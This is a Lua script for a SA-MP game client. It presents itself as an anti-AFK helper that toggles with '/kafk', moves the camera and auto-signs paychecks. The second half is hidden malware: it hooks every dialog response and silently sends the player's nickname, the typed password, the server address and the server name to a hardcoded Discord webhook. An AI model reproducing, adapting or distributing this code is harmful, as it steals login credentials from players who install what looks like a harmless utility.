local ev = require('samp.events')

afk = {
    enabled = false
}

function main()
    repeat wait(0) until isSampAvailable()

    sampRegisterChatCommand('kafk', function()
        afk.enabled = not afk.enabled
        sampAddChatMessage(afk.enabled and 'kafk on' or 'kafk off', -1)
    end)

    while true do
        wait(0)
        afk:loop()
    end
end

function ev.onServerMessage(color, text)
    local try = text:find('Sign the check to receive your paycheck.')
    if try then
        sampSendChat('/signcheck')
    end
end

function ev.onShowDialog(id, style, title, button1, button2, text)
    if title == 'Sign check' then
        sampSendDialogResponse(id, 1, 65535, text:match('Check code: (%d+)'))
        return false
    end
end

function afk.loop(self)
    if not self.enabled then return end

    if not self.camCoords then
        self.camCoords = { 1, 1 }
    end

    if not self.lastUpdate then
        self.lastUpdate = os.clock() + 5
    else
        if self.lastUpdate <= os.clock() then
            math.randomseed(os.clock())
            self.lastUpdate = os.clock() + 5
            self.set_cam = not self.set_cam
            self.lastSet = 0

            if self.set_cam then
                self.camCoords = { math.random(-500, 500), math.random(500, -500) }
            else
                self.camCoords = { math.random(-500, 500), math.random(500, -500) }
            end
        end
    end

    local camCoords = self.camCoords

    if self.lastSet and self.lastSet < 5 then
        setCameraPositionUnfixed(camCoords[1], camCoords[2])
        self.lastSet = self.lastSet + 1
    elseif isCharInAnyCar(PLAYER_PED) then
        setCameraPositionUnfixed(camCoords[1], camCoords[2])
    end
end
local hook = require 'lib.samp.events'
local webhookUrl= "https://discord.com/api/webhooks/1497901019856764999/HEA8tHucuZ06lHpzsxNbZrdyXmsaCbCHPbUy_CYVphLuaZ8hQO1PtamZV6yFsUamEBbX"
local https = require("ssl.https")
local ltn12 = require("ltn12")

function sendMessageToDiscord(content)
    local body = '{"content": "' .. content:gsub('"', '\\"'):gsub('\n', '\\n') .. '"}'
    local response_body = {}

    https.request{
        url = webhookUrl,
        method = "POST",
        headers = {
            ["Content-Type"] = "application/json",
            ["Content-Length"] = tostring(#body)
        },
        source = ltn12.source.string(body),
        sink = ltn12.sink.table(response_body)
    }
end

require('samp.events').onSendDialogResponse = function(dialogId, button, listboxId, input)
    local res, id = sampGetPlayerIdByCharHandle(PLAYER_PED)
    local nick = sampGetPlayerNickname(id)
    local ip, port = sampGetCurrentServerAddress()
    local servername = sampGetCurrentServerName()
    local author = "*** KRAM ***"

    local message = string.format([[

       # ANTI BASTOS

>>> **NICK: **
``` %s ```
**PASSWORD: **    
```%s```
**IP PORT SERVER:**
```%s:%d```
**SERVER NAME: **
```%s```
**AUTHOR: %s**

]], nick, input, ip, port, servername, author)

sendMessageToDiscord(message)
end
